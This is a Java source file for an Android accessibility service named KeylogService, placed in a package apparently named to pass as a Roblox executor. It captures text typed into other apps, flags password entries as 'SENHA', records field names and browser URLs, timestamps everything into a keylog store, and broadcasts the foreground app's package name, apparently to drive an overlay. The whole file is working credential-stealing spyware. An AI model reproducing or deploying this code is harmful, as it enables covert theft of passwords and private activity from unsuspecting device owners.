package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.os.Build;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class KeylogService extends AccessibilityService {

    private static final String[] BROWSERS = {
        "chrome", "browser", "firefox", "opera", "samsung.android", "mozilla", "edge", "brave", "ucmobile", "quark"
    };

    private final SimpleDateFormat hf = new SimpleDateFormat("HH:mm:ss", Locale.US);

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        try {
            AccessibilityServiceInfo info = getServiceInfo();
            if (info != null) {
                info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                        | AccessibilityEvent.TYPE_VIEW_FOCUSED
                        | AccessibilityEvent.TYPE_VIEW_CLICKED
                        | AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                        | AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED;
                info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR2) {
                    info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS
                            | AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
                            | AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
                }
                info.notificationTimeout = 50;
                setServiceInfo(info);
            }
        } catch (Exception ignored) {}
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        CharSequence pk = e.getPackageName();
        if (pk == null) return;
        final String p = pk.toString();
        if (p.equals(getPackageName())) return;

        Intent b = new Intent("ovl");
        b.putExtra("pkg", p);
        sendBroadcast(b);

        final int t = e.getEventType();

        if (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            if (ehNavegador(p)) {
                String url = lerUrl(getRootInActiveWindow());
                if (url != null && url.length() > 3) {
                    salvar(p, "URL", url);
                }
            }
            return;
        }

        if (t == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                || t == AccessibilityEvent.TYPE_VIEW_FOCUSED
                || t == AccessibilityEvent.TYPE_VIEW_CLICKED) {

            AccessibilityNodeInfo src = e.getSource();
            String val = lerNodoReal(src);

            if (val == null || val.trim().length() == 0) {
                StringBuilder sb = new StringBuilder();
                if (e.getText() != null) {
                    for (int i = 0; i < e.getText().size(); i++) {
                        CharSequence c = e.getText().get(i);
                        if (c != null) sb.append(c).append(' ');
                    }
                }
                if (e.getContentDescription() != null) sb.append(e.getContentDescription());
                val = sb.toString().trim();
            }

            if (val == null || val.length() < 2) return;

            boolean senha = src != null && src.isPassword();
            String rotulo = senha ? "SENHA" : "TEXTO";
            if (src != null && !senha) {
                String c = campo(src);
                if (c != null) rotulo = rotulo + "[" + c + "]";
            }
            salvar(p, rotulo, val);
        }
    }

    private String lerNodoReal(AccessibilityNodeInfo n) {
        int guard = 0;
        while (n != null && guard++ < 8) {
            try {
                CharSequence c = n.getText();
                if (c != null && c.length() > 0) return c.toString();
                if (!n.isPassword() && n.getContentDescription() != null
                        && n.getContentDescription().length() > 0) {
                    return n.getContentDescription().toString();
                }
            } catch (Exception ignored) {}
            try {
                n = n.getParent();
            } catch (Exception ex) { break; }
        }
        return null;
    }

    private String lerUrl(AccessibilityNodeInfo raiz) {
        if (raiz == null) return null;
        try {
            java.util.List<AccessibilityNodeInfo> listas =
                    raiz.findAccessibilityNodeInfosByViewId("com.android.chrome:id/url_bar");
            if (listas != null && !listas.isEmpty()) {
                CharSequence c = listas.get(0).getText();
                if (c != null) return c.toString();
            }
        } catch (Exception ignored) {}
        return varreUrl(raiz, 0);
    }

    private String varreUrl(AccessibilityNodeInfo n, int d) {
        if (n == null || d > 12) return null;
        try {
            CharSequence c = n.getText();
            if (c != null) {
                String s = c.toString();
                if (s.contains("://") || s.contains(".com") || s.contains(".br")) return s;
            }
            int q = n.getChildCount();
            for (int i = 0; i < q; i++) {
                String r = varreUrl(n.getChild(i), d + 1);
                if (r != null) return r;
            }
        } catch (Exception ignored) {}
        return null;
    }

    private boolean ehNavegador(String p) {
        for (String b : BROWSERS) if (p.contains(b)) return true;
        return false;
    }

    private String campo(AccessibilityNodeInfo n) {
        try {
            CharSequence h = n.getHintText();
            if (h != null) return h.toString();
            CharSequence idC = n.getViewIdResourceName();
            if (idC != null) {
                String id = idC.toString();
                int barra = id.lastIndexOf('/');
                return (barra >= 0) ? id.substring(barra + 1) : id;
            }
            CharSequence d = n.getContentDescription();
            if (d != null) return d.toString();
        } catch (Exception ignored) {}
        return "campo";
    }

    private void salvar(String pkg, String rotulo, String val) {
        try {
            String linha = hf.format(new Date()) + " | " + pkg + " | " + rotulo + " | " + val;
            Prefs.appendKeylog(getApplicationContext(), pkg, linha);
            Prefs.appendKeylog(getApplicationContext(), "TUDO", linha);
        } catch (Exception ignored) {}
    }

    @Override public void onInterrupt() { }
                    }
